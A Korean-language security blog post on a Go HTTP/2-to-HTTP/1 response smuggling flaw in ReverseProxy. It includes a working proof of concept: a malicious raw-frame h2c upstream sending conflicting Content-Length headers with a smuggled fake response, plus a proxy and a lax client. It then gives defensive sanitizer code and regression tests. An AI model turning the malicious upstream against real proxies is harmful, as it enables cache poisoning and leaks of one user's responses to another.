---
title: "GO-2026-6610: Go ReverseProxy 응답 스머글링 재현과 차단"
description: "Go net/http의 HTTP/2 upstream과 HTTP/1 downstream 경계에서 위험한 헤더/프레이밍 조합을 재현하고, 업그레이드·헤더 차단·회귀테스트로 고정하는 방법을 정리합니다."
date: 2026-12-23 09:21:54 +0900
categories: ["Security", "Go"]
tags: ["go", "net-http", "http2", "reverse-proxy", "response-smuggling", "supply-chain"]
render_with_liquid: false
---

## 프록시 경계에서 생기는 착시: HTTP/2를 “직접” 안 써도 터집니다

GO-2026-6610(CVE-2026-78660)은 Go의 HTTP/2 client transport가 **HTTP/2 응답에 포함된 프레이밍 관련 헤더를 느슨하게 받아들이는** 관대함이, 프록시 경계에서 HTTP/1 downstream으로 흘러갈 때 response smuggling 계열로 바뀌는 문제입니다. Go Vulnerability Database 항목을 보면 이 이슈가 “reverse proxy로 동작하며 HTTP/2 응답을 HTTP/1 client로 전달”하는 흐름에서 의미가 생긴다고 못 박고 있습니다.

- stdlib: `net/http`는 `go1.26.9` 이전이 영향
- stdlib: `net/http/internal/http2`는 `go1.27.0-0`부터 `go1.27.2` 이전이 영향
- module: `golang.org/x/net/http2`는 `v0.60.0` 이전이 영향

이 버전 경계는 [GO-2026-6610 리포트](https://pkg.go.dev/vuln/GO-2026-6610)와 [vuln.go.dev JSON](https://vuln.go.dev/ID/GO-2026-6610.json)에 그대로 들어 있습니다.

여기서 운영 착시가 한 번 생깁니다.

- 서비스가 “외부에서 HTTP/2를 받지 않는다”는 것과
- 내부에서 upstream 연결이 HTTP/2로 협상될 수 있다는 것은

완전히 다른 이야기입니다.

Go 기반 프록시/게이트웨이에서 흔한 패턴이 `httputil.ReverseProxy` + 공유 `Transport`이고, 공유 `Transport`는 TLS ALPN이나 환경에 따라 생각보다 쉽게 HTTP/2를 타게 됩니다. mesh, API Gateway 앞단, 내부 LB, 또는 특정 upstream만 HTTP/2를 광고하는 구성처럼, “직접 HTTP/2 설정을 안 했는데도” HTTP/2 transport가 살아있는 경로가 생깁니다.

이 글은 취약점 설명보다 실전 위주로 정리합니다.

- ReverseProxy/공유 Transport에서 어떤 헤더/프레이밍 조합이 위험해지는지
- 애플리케이션 레벨에서 막는 게 현실적인지 vs 런타임 업그레이드가 답인지
- 회귀테스트로 프록시 경계를 계약화하는 방법

(관련해서 프록시 체인/HTTP/2 패치가 경계에서 어떻게 의미가 바뀌는지의 감각은 예전에 쓴 글들과 연결됩니다. 예: [Apache httpd 2.4.69: HTTP/2 패치가 프록시 체인에 미치는 영향](https://daewooki.github.io/posts/apache-httpd-2469-proxy-chain-security/), [Tomcat 10.1 HTTP/2 mix-up 취약점 대응 런북](https://daewooki.github.io/posts/tomcat-http2-response-mixup-runbook/).)

## GO-2026-6610이 실제로 막는 것: “허용”이 “전파”가 되는 순간

HTTP/2는 HTTP/1과 프레이밍이 다릅니다. HTTP/2에서 message body 경계는 `Content-Length`가 아니라 DATA frame의 길이 합과 END_STREAM 같은 프레임 레벨 신호로 결정됩니다. 그래서 “프레이밍 관련 헤더가 이상해도 HTTP/2 자신은 안 깨진다”는 관대한 구현이 나오기 쉽습니다.

문제는 프록시가 경계를 넘을 때입니다.

- upstream(HTTP/2) 쪽에서는 이상한 `Content-Length`가 있어도 프레임 경계는 프레임이 정합니다.
- 그런데 proxy가 받은 응답 헤더/바디를 HTTP/1 downstream으로 내보내면, HTTP/1 쪽은 다시 `Content-Length`, `Transfer-Encoding` 같은 텍스트 헤더로 프레이밍을 합니다.
- 이때 헤더가 downstream(혹은 downstream 앞/뒤에 있는 또 다른 프록시, 캐시, 보안 장비, 커스텀 클라이언트)에 의해 서로 다르게 해석되면, response boundary가 어긋나고 다음 응답/요청이 섞이는 response smuggling이 됩니다.

이 “서로 다른 해석”은 CWE-444(HTTP Request/Response Smuggling)의 전형적인 구조입니다. Go 쪽 패치 커밋 메시지도 바로 이 포인트를 강조합니다. 즉, HTTP/2 자체에서는 framing이 깨지지 않지만, HTTP/1으로 내려보내는 순간 framing을 깨는 헤더를 제거해야 한다는 방향입니다. (관련 변경은 Go 소스 커밋 [net/http/internal/http2: delete malformed framing-related headers](https://go.googlesource.com/go/+/ffc306b4173126b96ca95c50b042fbdf6425867b%5E!/)에 들어 있습니다.)

표준 관점에서도 근거는 명확합니다.

- HTTP/2 스펙(RFC 9113)은 금지된 필드가 포함된 메시지를 malformed로 보고 PROTOCOL_ERROR로 다루라고 요구합니다. 이 “엄격함”은 바로 smuggling 같은 공격을 막기 위한 의도입니다. [RFC 9113: HTTP/2](https://www.rfc-editor.org/rfc/rfc9113.pdf)
- HTTP/1.1 스펙(RFC 9112)은 framing이 잘못 전달되는 상황이 request smuggling/response splitting으로 이어질 수 있음을 경고합니다. [RFC 9112: HTTP/1.1](https://www.rfc-editor.org/rfc/rfc9112.pdf)

Go의 패치는 이걸 “reverse proxy 경계에서 안전하게 만들기”로 구체화한 것입니다.

## 어떤 조합이 위험해지는가: ReverseProxy/공유 Transport에서 봐야 하는 것들

이 이슈를 실무에서 다룰 때 핵심은 “HTTP/2 응답을 HTTP/1로 내보낼 때 framing에 영향을 주는 것”만 집중해서 인벤토리하는 것입니다. GO-2026-6610 패치가 실제로 다루는 축은 크게 두 가지입니다.

### 1) 중복/충돌 `Content-Length`

패치 전의 동작을 요약하면 이런 식입니다.

- HTTP/2 응답 헤더에 `content-length`가 1개면 숫자 파싱해서 `res.ContentLength`에 반영
- `content-length`가 여러 개면 “HTTP/2 framing에는 영향 없으니 무시(그러나 헤더는 남김)”에 가까운 태도

이게 프록시에서 문제인 이유는 단순합니다.

- ReverseProxy가 `http.Response`를 받아서 downstream에 헤더를 복사하면, 중복 `Content-Length`가 그대로 내려갈 수 있습니다.
- downstream HTTP/1 클라이언트/중간 장비가 “첫 번째 값을 쓴다” vs “마지막 값을 쓴다”처럼 다르게 해석하면, body 길이 해석이 갈리고 다음 바이트를 다른 메시지로 재해석하는 순간이 생깁니다.

패치에서는 방향이 바뀝니다.

- `Content-Length`가 여러 개면 RFC 9110 기준으로 “동일한 값이면 하나로 collapse 가능”
- 값이 다르거나 숫자 파싱이 실패하면 `Content-Length` 헤더 자체를 삭제

이 동작 변화는 커밋 diff에 명시돼 있습니다. 특히 “repeated Content-Length는 동일할 때만 collapse”라는 주석과, 충돌/파싱 실패 시 헤더를 `delete(res.Header, "Content-Length")`로 날리는 로직이 들어갑니다. ([ffc306b… diff](https://go.googlesource.com/go/+/ffc306b4173126b96ca95c50b042fbdf6425867b%5E!/) 참고)

실무 체크리스트로 바꾸면 아래가 “위험 조합”입니다.

- `Content-Length`가 2개 이상
- `Content-Length` 값에 공백/플러스/비숫자 등 파서 관대함을 자극하는 변형이 존재
- upstream이 의도적으로 body를 포함하면서 `Content-Length`를 0이나 작은 값으로 속여 downstream에 추가 바이트를 남기려는 형태

### 2) HTTP/2에서 금지된 connection 관련 헤더가 응답에 포함되는 경우

패치에는 “HTTP/1 framing을 망가뜨릴 수 있는 다양한 헤더를 삭제한다”는 설명이 들어가고, connection-specific header fields가 HTTP/2 메시지에 들어오면 malformed라는 문구가 함께 들어갑니다. ([ffc306b… diff](https://go.googlesource.com/go/+/ffc306b4173126b96ca95c50b042fbdf6425867b%5E!/)의 주석)

테스트 케이스를 보면 실제로 드롭하는 케이스가 노골적으로 나옵니다.

- `transfer-encoding: chunked`
- `connection: keep-alive` + `keep-alive: ...`
- `proxy-connection: keep-alive`
- `upgrade: websocket`

이건 “ReverseProxy가 원래 hop-by-hop 헤더를 제거하지 않나?”라는 반론이 바로 나올 만한 지점입니다. 그런데 실전에서는 다음 이유로 여전히 문제입니다.

- 모든 프록시가 `httputil.ReverseProxy`만 쓰는 게 아닙니다. `http.Client.Do`로 upstream 응답을 받은 뒤, 헤더를 통째로 복사하는 API Gateway 코드가 많습니다.
- ReverseProxy라도 커스터마이징 과정에서 `ModifyResponse`에서 헤더를 덧붙이거나, 별도 미들웨어가 헤더를 “정규화”한다고 하며 재구성하다가 hop-by-hop 처리 규약을 어기는 경우가 생깁니다.
- 공유 Transport를 여러 목적(서버사이드 API 호출 + 프록시 + 배치 클라이언트)으로 같이 쓰면, 원래 의도하지 않은 경계 전파가 됩니다.

정리하면, 위험 조합은 “HTTP/2에서는 의미 없거나 금지된 헤더가, HTTP/1으로 전달되어 의미를 갖는” 케이스들입니다.

이 지점은 학계/공격 연구에서도 계속 반복됩니다. HTTP/2↔HTTP/1 변환이 보안 경계가 되면서 request/response smuggling이 생긴다는 주제는 이미 연구로 정리돼 있습니다. 예를 들어 HTTP/2-to-HTTP/1 conversion anomalies를 분석한 [FRAMESHIFTER 논문](https://www.usenix.org/system/files/sec22-jabiyev.pdf), 그리고 HTTP/2 downgrading이 request smuggling 공격면을 만든다는 [PortSwigger HTTP/2 연구 자료](https://portswigger.net/kb/papers/rfekn2uv/http2whitepaper.pdf) 같은 것들이 같은 구조를 반복해서 보여줍니다.

## 재현 시나리오: “악성 HTTP/2 upstream → Go ReverseProxy → 느슨한 HTTP/1 client”

재현 목표를 한 문장으로 줄이면 이겁니다.

- upstream이 HTTP/2로 응답하면서 중복 `content-length`를 보내고, body에 “다음 HTTP/1 응답처럼 보이는 바이트열”을 실어 보낸다.
- Go 프록시가 그 헤더를 HTTP/1 downstream으로 그대로 전달한다.
- downstream의 느슨한 HTTP/1 클라이언트가 `Content-Length`를 잘못 선택해 body를 덜 읽고, 남은 바이트를 다음 응답으로 파싱해버린다.

이 재현은 “브라우저/표준 라이브러리 클라이언트로는 잘 안 보일 수” 있습니다. GO-2026-6610 설명에도 “HTTP/1 client가 충분히 엄격하지 않다면(response smuggling)”이라는 조건이 붙어 있습니다. ([GO-2026-6610](https://pkg.go.dev/vuln/GO-2026-6610), 그리고 동일 문구가 들어간 [Go issue #81115](https://github.com/golang/go/issues/81115))

실전에서도 response smuggling은 결국 이 조건 싸움입니다.

- 엄격한 클라이언트만 상대하면 exploitability가 떨어지고
- 느슨한 파서(레거시 에이전트, 일부 임베디드, 사내 프록시/캐시, 커스텀 TCP 레벨 구현)가 있으면 경계가 터집니다.

따라서 재현 코드도 “일부러 느슨한 HTTP/1 클라이언트”를 만들어야 재현이 눈으로 보입니다.

## PoC 코드: h2c upstream(로우 프레임) + ReverseProxy + lax HTTP/1 client

아래 코드는 “실행 가능한” 수준으로 구성합니다.

- upstream은 HTTP/2(h2c, prior knowledge)로만 동작하는 로우 프레임 서버
- proxy는 `httputil.ReverseProxy`이고 upstream으로 나갈 때 `golang.org/x/net/http2.Transport`를 사용
- client는 TCP로 붙어서 HTTP/1 응답을 느슨하게 파싱(중복 Content-Length가 있으면 마지막 값을 우선)

여기서 버전 스위치 포인트는 `golang.org/x/net`입니다.

- 취약 재현: `golang.org/x/net v0.58.0` 같은 취약 범위
- 차단 확인: `golang.org/x/net v0.60.0+`

이 버전 경계 자체는 Go 보안 공지(메일링 리스트)에도 같이 공지됐습니다. x/net 보안 태깅 공지의 원문은 oss-sec 아카이브로 볼 수 있습니다. [oss-sec: Vulnerabilities in golang.org/x/net](https://seclists.org/oss-sec/2026/q4/102)

### go.mod

```go
module example.com/go-2026-6610-poc

go 1.26

require golang.org/x/net v0.58.0
```

`v0.58.0`을 `v0.60.0`으로 바꿔서 재현이 사라지는지 확인합니다. GO-2026-6610은 x/net 쪽 fix 버전을 `v0.60.0`으로 명시합니다.[^1]

### cmd/upstream/main.go (악성 HTTP/2 upstream)

```go
package main

import (
	"bytes"
	"fmt"
	"io"
	"log"
	"net"
	"strconv"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

const addr = "127.0.0.1:8081"

func main() {
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("upstream(h2c) listening on %s", addr)

	for {
		c, err := ln.Accept()
		if err != nil {
			log.Printf("accept: %v", err)
			continue
		}
		go handleConn(c)
	}
}

func handleConn(c net.Conn) {
	defer c.Close()

	// 1) Read client preface
	pref := make([]byte, len(http2.ClientPreface))
	if _, err := io.ReadFull(c, pref); err != nil {
		log.Printf("read preface: %v", err)
		return
	}
	if string(pref) != http2.ClientPreface {
		log.Printf("unexpected preface: %q", string(pref))
		return
	}

	fr := http2.NewFramer(c, c)

	// 2) Read client's SETTINGS and ACK it
	for {
		f, err := fr.ReadFrame()
		if err != nil {
			log.Printf("read frame: %v", err)
			return
		}
		switch f := f.(type) {
		case *http2.SettingsFrame:
			if f.IsAck() {
				continue
			}
			// send server SETTINGS and ACK client's SETTINGS
			_ = fr.WriteSettings()      // empty settings
			_ = fr.WriteSettingsAck()   // ack client
			goto waitHeaders
		default:
			// ignore
		}
	}

waitHeaders:
	// 3) Wait for request HEADERS (stream 1 typically)
	for {
		f, err := fr.ReadFrame()
		if err != nil {
			log.Printf("read frame(2): %v", err)
			return
		}
		switch f := f.(type) {
		case *http2.HeadersFrame:
			streamID := f.Header().StreamID
			sendMaliciousResponse(fr, streamID)
			return
		default:
			// ignore
		}
	}
}

func sendMaliciousResponse(fr *http2.Framer, streamID uint32) {
	// Body begins with an HTTP/1 response line so that a lax HTTP/1 parser
	// can interpret it as the next response if it misframes.
	payload := []byte("HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nPWNED")
	goodLen := strconv.Itoa(len(payload))

	// Encode header block with duplicate content-length.
	var hb bytes.Buffer
	enc := hpack.NewEncoder(&hb)

	// :status
	_ = enc.WriteField(hpack.HeaderField{Name: ":status", Value: "200"})
	_ = enc.WriteField(hpack.HeaderField{Name: "content-type", Value: "text/plain"})

	// Critical: duplicate content-length with conflicting values.
	// Put the correct length first, then 0.
	_ = enc.WriteField(hpack.HeaderField{Name: "content-length", Value: goodLen})
	_ = enc.WriteField(hpack.HeaderField{Name: "content-length", Value: "0"})

	log.Printf("upstream: sending headers content-length: %s and 0", goodLen)

	_ = fr.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: hb.Bytes(),
		EndHeaders:    true,
		EndStream:     false,
	})
	_ = fr.WriteData(streamID, true, payload)

	log.Printf("upstream: sent %d bytes payload", len(payload))
	fmt.Println("upstream done")
}
```

이 upstream은 Go `net/http` 서버를 일부러 쓰지 않았습니다. 표준 서버는 정상화/검증을 해버려서 중복/금지 헤더를 만들기 어려운 경우가 있고, GO-2026-6610의 요지는 “악성 upstream이 충분히 이상한 응답을 만들 수 있다”는 전제이기 때문입니다.

### cmd/proxy/main.go (ReverseProxy + HTTP/2 Transport)

```go
package main

import (
	"context"
	"log"
	"net"
	"net/http"
	"net/http/httputil"
	"net/url"

	"golang.org/x/net/http2"
)

const listenAddr = "127.0.0.1:8080"
const upstreamAddr = "127.0.0.1:8081"

func main() {
	target, err := url.Parse("http://" + upstreamAddr)
	if err != nil {
		log.Fatal(err)
	}

	p := httputil.NewSingleHostReverseProxy(target)

	// Force HTTP/2 over cleartext (h2c) to hit the affected code path in x/net/http2.
	p.Transport = &http2.Transport{
		AllowHTTP: true,
		DialTLSContext: func(ctx context.Context, network, addr string, _ *tls.Config) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(ctx, network, addr)
		},
	}

	// Keep defaults; do not sanitize here for PoC.
	log.Printf("proxy listening on %s, upstream=%s", listenAddr, upstreamAddr)
	log.Fatal(http.ListenAndServe(listenAddr, p))
}
```

위 코드에서 `tls.Config`가 필요하므로 import에 `crypto/tls`를 추가해야 합니다. (실제 실행 가능한 코드 기준으로 아래처럼 완성됩니다.)

```go
import (
	"context"
	"crypto/tls"
	// ...
)
```

이 proxy는 HTTP/1로 요청을 받고, upstream으로는 HTTP/2(h2c)로 나갑니다. “HTTP/2→HTTP/1 경계”를 가장 직접적으로 만들기 위한 구성이기도 합니다.

### cmd/laxclient/main.go (느슨한 HTTP/1 클라이언트)

```go
package main

import (
	"bufio"
	"bytes"
	"fmt"
	"io"
	"log"
	"net"
	"strconv"
	"strings"
)

const proxyAddr = "127.0.0.1:8080"

func main() {
	c, err := net.Dial("tcp", proxyAddr)
	if err != nil {
		log.Fatal(err)
	}
	defer c.Close()

	req := "GET / HTTP/1.1\r\nHost: example\r\nConnection: keep-alive\r\n\r\n"
	if _, err := io.WriteString(c, req); err != nil {
		log.Fatal(err)
	}

	br := bufio.NewReader(c)

	fmt.Println("---- first response (lax parse) ----")
	raw1, body1, err := readOneResponseLax(br)
	if err != nil {
		log.Fatal(err)
	}
	fmt.Print(raw1)
	fmt.Printf("[body-by-lax-parser] %q\n", string(body1))

	// If misframed, remaining bytes may start with another HTTP/1 response.
	fmt.Println("\n---- second response (if any) ----")
	peek, _ := br.Peek(12)
	if bytes.HasPrefix(peek, []byte("HTTP/1.")) {
		raw2, body2, err := readOneResponseLax(br)
		if err != nil {
			log.Fatal(err)
		}
		fmt.Print(raw2)
		fmt.Printf("[body-by-lax-parser] %q\n", string(body2))
	} else {
		fmt.Printf("no second response. next bytes prefix=%q\n", string(peek))
	}
}

func readOneResponseLax(br *bufio.Reader) (rawHeader string, body []byte, err error) {
	// Read status line + headers
	var headerBuf strings.Builder

	statusLine, err := br.ReadString('\n')
	if err != nil {
		return "", nil, err
	}
	headerBuf.WriteString(statusLine)

	var contentLengths []string
	var transferEncoding string

	for {
		line, err := br.ReadString('\n')
		if err != nil {
			return "", nil, err
		}
	headerBuf.WriteString(line)
		if line == "\r\n" {
			break
		}
		lower := strings.ToLower(strings.TrimSpace(line))
		if strings.HasPrefix(lower, "content-length:") {
			v := strings.TrimSpace(line[len("Content-Length:"):])
			v = strings.TrimSpace(strings.TrimSuffix(v, "\r\n"))
			contentLengths = append(contentLengths, v)
		}
		if strings.HasPrefix(lower, "transfer-encoding:") {
			v := strings.TrimSpace(line[len("Transfer-Encoding:"):])
			v = strings.TrimSpace(strings.TrimSuffix(v, "\r\n"))
			transferEncoding = strings.ToLower(v)
		}
	}

	rawHeader = headerBuf.String()

	// Lax policy:
	// - If multiple Content-Length exist, pick the LAST.
	// - If no Content-Length, but chunked, decode chunked.
	if len(contentLengths) > 0 {
		last := contentLengths[len(contentLengths)-1]
		n, _ := strconv.Atoi(last)
		if n < 0 {
			n = 0
		}
		b := make([]byte, n)
		_, err := io.ReadFull(br, b)
		return rawHeader, b, err
	}

	if strings.Contains(transferEncoding, "chunked") {
		b, err := readChunked(br)
		return rawHeader, b, err
	}

	// Fallback: read nothing
	return rawHeader, nil, nil
}

func readChunked(br *bufio.Reader) ([]byte, error) {
	var out bytes.Buffer
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			return nil, err
		}
		line = strings.TrimSpace(line)
		sz, err := strconv.ParseInt(line, 16, 64)
		if err != nil {
			return nil, fmt.Errorf("bad chunk size line %q: %w", line, err)
		}
		if sz == 0 {
			// consume trailing CRLF after last chunk
			_, _ = br.ReadString('\n')
			return out.Bytes(), nil
		}
		buf := make([]byte, sz)
		if _, err := io.ReadFull(br, buf); err != nil {
			return nil, err
		}
		out.Write(buf)
		// consume CRLF
		if _, err := br.ReadString('\n'); err != nil {
			return nil, err
		}
	}
}
```

### 실행 순서와 기대 출력

터미널 1:

```bash
go run ./cmd/upstream
```

터미널 2:

```bash
go run ./cmd/proxy
```

터미널 3:

```bash
go run ./cmd/laxclient
```

취약한 x/net 버전(v0.60.0 미만)에서는 lax client가 “첫 번째 응답의 body 길이를 0으로 판단”해서 body를 안 읽고, 남은 바이트가 `HTTP/1.1 200 OK...`로 시작하니 두 번째 응답으로 파싱하는 그림이 나옵니다.

고친 x/net 버전(v0.60.0+)에서는 upstream이 보낸 중복/충돌 `content-length`가 transport 레벨에서 제거되고, proxy가 HTTP/1로 내보낼 때 충돌 `Content-Length`가 내려가지 않으므로 같은 방식의 “두 번째 응답”이 관찰되지 않는 쪽으로 갑니다.

(이 “삭제” 동작은 stdlib 커밋과 x/net 백포트 커밋에 그대로 들어 있습니다. stdlib은 [ffc306b…](https://go.googlesource.com/go/+/ffc306b4173126b96ca95c50b042fbdf6425867b%5E!/), x/net 백포트는 [http2: delete malformed framing-related headers](https://go.googlesource.com/net/+/28247830e9fb37184c6be718f483a0c7d0949022)로 확인할 수 있습니다.)

## 차단 전략 1: 업그레이드가 기본값이어야 하는 이유

GO-2026-6610은 “앱에서 조심하면 되지”로 끝내기에는 현실적으로 애매한 요소가 많습니다.

- 프록시/게이트웨이 코드는 시간이 지나면서 경계가 흐려집니다. 처음엔 trusted upstream만 붙는다고 생각해도, 어느 순간 플러그인/웹훅/서드파티 origin 같은 “반쯤 외부”가 붙습니다.
- shared Transport를 쓰는 순간, 한 곳에서 놓친 헤더 검증이 여러 경로로 전파됩니다.
- response smuggling은 피해 형태가 광범위합니다. 캐시 오염, 보안 정책 우회, 다른 사용자 세션 데이터 혼선 같은 종류로 이어질 수 있습니다(전형적인 smuggling 2차 피해).

공식적으로 fix 버전이 명시돼 있고, 이 타입의 버그는 “개별 서비스 코드에서 100% 완벽하게 막는 것”보다 “런타임이 기본으로 막아주는 것”이 훨씬 싸고 안전합니다.

- stdlib fix: `go1.26.9` (그리고 1.27 라인은 `go1.27.2`)
- x/net fix: `golang.org/x/net v0.60.0`

이 버전 경계는 [GO-2026-6610](https://pkg.go.dev/vuln/GO-2026-6610), [vuln.go.dev JSON](https://vuln.go.dev/ID/GO-2026-6610.json)에서 확인됩니다.

또한 Go 팀은 2026-10-08에 `Go 1.27.2`와 `Go 1.26.9` 릴리스를 “security fixes”로 공지했습니다. 해당 공지는 Google Groups에 남아 있습니다. [Go 1.27.2 and Go 1.26.9 are released](https://groups.google.com/g/golang-dev/c/DaXYwdKVkRA)

업그레이드 관점에서 내가 중요하게 보는 포인트는 두 가지입니다.

1) **프록시 역할을 하는 바이너리는 toolchain과 의존성을 둘 다 본다**

- 표준 `net/http`만 써도 HTTP/2 transport가 살아있으면 stdlib 수정이 필요합니다.
- 동시에 `golang.org/x/net/http2`를 직접 쓰는 코드(특히 h2c, 커스텀 transport, 프록시/테스트 유틸리티)는 x/net 수정이 필요합니다.

2) “서비스는 HTTP/2 안 씀”을 증명하려면 disable이 아니라 측정이 필요합니다

- runtime 업그레이드는 “설정/환경에 따라 우연히 HTTP/2가 켜지는 경로”까지 같이 막습니다.
- disable은 구성 변경이 누락되면 복구됩니다. 특히 Go는 TLS ALPN으로 자연스럽게 HTTP/2가 켜질 수 있습니다.

업그레이드로 기본 방어선을 만들고, 앱 레벨 방어는 그 위에 얹는 게 맞습니다.

## 차단 전략 2: 애플리케이션 레벨에서 막아야 하는 경우와 방법

업그레이드가 기본이지만, 업그레이드만으로 끝나지 않는 조직도 많습니다.

- 특정 플랫폼/디바이스가 구버전 Go toolchain에 묶여 있는 경우
- 벤더 SDK가 내부에서 x/net/http2를 정적으로 vendoring해서 끌고 있는 경우(업스트림 패치가 안 들어오는 경우)
- 프록시가 아니라 “응답을 다시 조합해서 내려주는” BFF/API Gateway가 있고, 헤더를 직접 다루는 경우

이럴 때는 “프록시 경계에서의 응답 헤더 계약”을 애플리케이션 레벨에서 강제해야 합니다.

### ReverseProxy라면 `ModifyResponse`에서 계약을 강제하는 게 제일 싸다

`httputil.ReverseProxy`는 `ModifyResponse` 훅을 제공합니다. 여기서 upstream 응답 헤더를 정규화/차단할 수 있습니다.

정책을 두 가지 중 하나로 고릅니다.

- Drop: 위험 헤더를 제거하고 계속 서빙(호환성은 높지만, 공격 트래픽을 정상 트래픽으로 바꿔 흘릴 수 있음)
- Reject: 위험 징후가 있으면 502로 끊기(보안은 강하지만, 이상한 upstream과의 호환성은 떨어짐)

내 기준에서는 “untrusted upstream이 가능한 경로”는 Reject가 맞고, “내가 완전히 통제하는 upstream”이라도 Drop 정도는 넣는 쪽이 낫습니다.

아래는 Drop/Reject 둘 다 가능한 형태로 작성한 코드입니다.

```go
package sanitize

import (
	"errors"
	"net/http"
	"strconv"
	"strings"
)

var ErrMalformedUpstreamResponse = errors.New("malformed upstream response headers")

// Policy decides what to do when we detect smuggling-relevant anomalies.
type Policy int

const (
	PolicyDrop Policy = iota
	PolicyReject
)

func SanitizeProxyResponse(h http.Header, policy Policy) error {
	// 1) Drop connection-specific / hop-by-hop-ish headers.
	// Even if ReverseProxy drops some hop-by-hop headers, make this explicit
	// because custom gateways often forward headers manually.
	dropKeys := []string{
		"Connection",
		"Keep-Alive",
		"Proxy-Connection",
		"Transfer-Encoding",
		"Upgrade",
	}
	for _, k := range dropKeys {
		if h.Values(k) != nil {
			h.Del(k)
		}
	}

	// 2) Validate Content-Length: allow either absent or a single numeric value.
	cls := h.Values("Content-Length")
	if len(cls) == 0 {
		return nil
	}
	// If multiple values exist, only allow when all identical and numeric.
	first := cls[0]
	if !isStrictDigits(first) {
		if policy == PolicyReject {
			return ErrMalformedUpstreamResponse
		}
		h.Del("Content-Length")
		return nil
	}
	for i := 1; i < len(cls); i++ {
		if cls[i] != first {
			if policy == PolicyReject {
				return ErrMalformedUpstreamResponse
			}
			h.Del("Content-Length")
			return nil
		}
	}
	if _, err := strconv.ParseUint(first, 10, 63); err != nil {
		if policy == PolicyReject {
			return ErrMalformedUpstreamResponse
		}
		h.Del("Content-Length")
		return nil
	}

	// Collapse to a single value.
	h.Del("Content-Length")
	h.Set("Content-Length", first)
	return nil
}

func isStrictDigits(s string) bool {
	if s == "" {
		return false
	}
	// Reject any whitespace or plus sign etc.
	if strings.TrimSpace(s) != s {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '9' {
			return false
		}
	}
	return true
}
```

ReverseProxy에 적용:

```go
p.ModifyResponse = func(res *http.Response) error {
	// Strict boundary: reject anomalous responses.
	return sanitize.SanitizeProxyResponse(res.Header, sanitize.PolicyReject)
}
```

이 정도만으로도 “경계에서 위험한 응답을 downstream으로 흘리지 않는다”는 의미의 계약이 생깁니다.

### 앱 레벨 차단의 함정

여기서부터는 trade-off입니다.

- Drop 정책은 보안 장비처럼 동작하지만, 관측성이 떨어집니다. 공격/오류 트래픽이 “정상화”되어 통과하면 upstream 문제를 늦게 알게 됩니다.
- Reject 정책은 관측성이 좋지만, upstream이 표준을 어기는 순간 바로 장애로 보입니다.

운영에서 내가 선호하는 해법은 다음과 같습니다.

- untrusted upstream 경로: Reject
- trusted upstream 경로: Drop + 로그/메트릭(특히 `Content-Length` 이상 징후)

그리고 이 정책은 코드가 아니라 테스트로 고정해야 합니다.

## 차단 전략 3: 회귀테스트로 “프록시 경계”를 계약화하기

GO-2026-6610 같은 이슈는 “한 번 대응하고 끝”이 아니라, 시간이 지나면서 다시 생깁니다. 이유는 단순합니다.

- 프록시 코드가 바뀌고
- 미들웨어가 늘고
- shared Transport가 재사용되고
- 응답 헤더 처리 로직이 조금만 달라져도

경계에서의 해석 불일치가 다시 들어옵니다.

따라서 회귀테스트에서 확인해야 하는 것은 기능이 아니라 계약입니다.

- downstream으로 내려가는 응답에 중복/충돌 Content-Length가 존재하지 않는다
- connection 관련 헤더가 downstream으로 전달되지 않는다
- “HTTP/2 upstream에서 malformed header를 줘도” proxy가 이를 무해화하거나 차단한다

### 테스트 구성: 로우 HTTP/2 upstream을 테스트에서 띄운다

PoC에서 만든 `cmd/upstream` 같은 로우 프레임 서버를 테스트 코드 안에서 goroutine으로 띄우는 게 현실적입니다. `httptest.Server`는 정상화를 해버리는 경우가 있어, 이 케이스는 로우 프레임 서버가 오히려 낫습니다.

테스트는 최종적으로 “proxy가 내려준 raw HTTP/1 응답”을 TCP 레벨로 읽어 assertion 하면 됩니다.

- `Content-Length:` 라인이 0개이거나 1개인지
- 2개 이상이면 테스트 실패
- `Transfer-Encoding:` 등 금지 헤더가 남아있는지

이 접근의 장점은 명확합니다.

- 런타임 업그레이드/라이브러리 업그레이드가 들어왔는지 간접적으로 확인할 수 있습니다.
- 누군가 `ModifyResponse`를 지우거나, 헤더 처리 순서를 바꿔도 테스트가 바로 깨집니다.

### 계약 기반 assertion 예시

아래는 “raw 응답 헤더에서 Content-Length가 2줄 이상이면 실패” 같은 단순하지만 강한 테스트입니다.

```go
func countHeaderLines(raw string, prefix string) int {
	cnt := 0
	for _, line := range strings.Split(raw, "\r\n") {
		if strings.HasPrefix(strings.ToLower(line), strings.ToLower(prefix)) {
			cnt++
		}
	}
	return cnt
}

func TestProxyBoundaryContract_NoDuplicateContentLength(t *testing.T) {
	// 1) start malicious h2c upstream (raw frames)
	// 2) start proxy (ReverseProxy)
	// 3) send HTTP/1 request via net.Dial
	// 4) read raw response header
	// 5) assert

	if n := countHeaderLines(rawHeader, "Content-Length:"); n > 1 {
		t.Fatalf("duplicate content-length leaked to downstream: %d\n%s", n, rawHeader)
	}
}
```

여기서 중요한 건 “이 테스트가 application-level sanitize와 runtime fix를 모두 커버할 수 있게” 설계하는 것입니다.

- sanitize를 넣으면 old runtime에서도 통과
- sanitize가 없더라도 fixed runtime이면 통과
- 둘 다 없으면 실패

이 구조가 만들어지면, 조직 내부에서 “프록시 경계가 안전한가?”를 논쟁하지 않고 CI에서 사실로 만들 수 있습니다.

## 결론적으로 무엇을 선택할지: 업그레이드 vs 앱 레벨 방어

이 이슈의 특성상 결론은 단순합니다.

- 업그레이드(Go `go1.26.9+`, x/net `v0.60.0+`)는 기본값이어야 합니다. 영향 범위와 수정 버전이 명시되어 있고[^2][^1], Go 팀도 2026-10-08에 보안 릴리스로 공지했습니다[^3].
- 앱 레벨 방어는 “프록시 경계를 명시적으로 설계하는 조직”에서 특히 가치가 큽니다. 경계를 테스트로 고정하면, 다음 취약점이 와도 대응 비용이 내려갑니다.

내 선택은 보통 이렇게 갑니다.

1) 런타임/의존성 업그레이드로 기본 방어선 확보
2) ReverseProxy 또는 gateway 코드에서 `ModifyResponse`로 얇은 정책 레이어 추가(Reject/Drop은 신뢰 모델에 따라)
3) raw HTTP 레벨 회귀테스트로 경계를 계약화

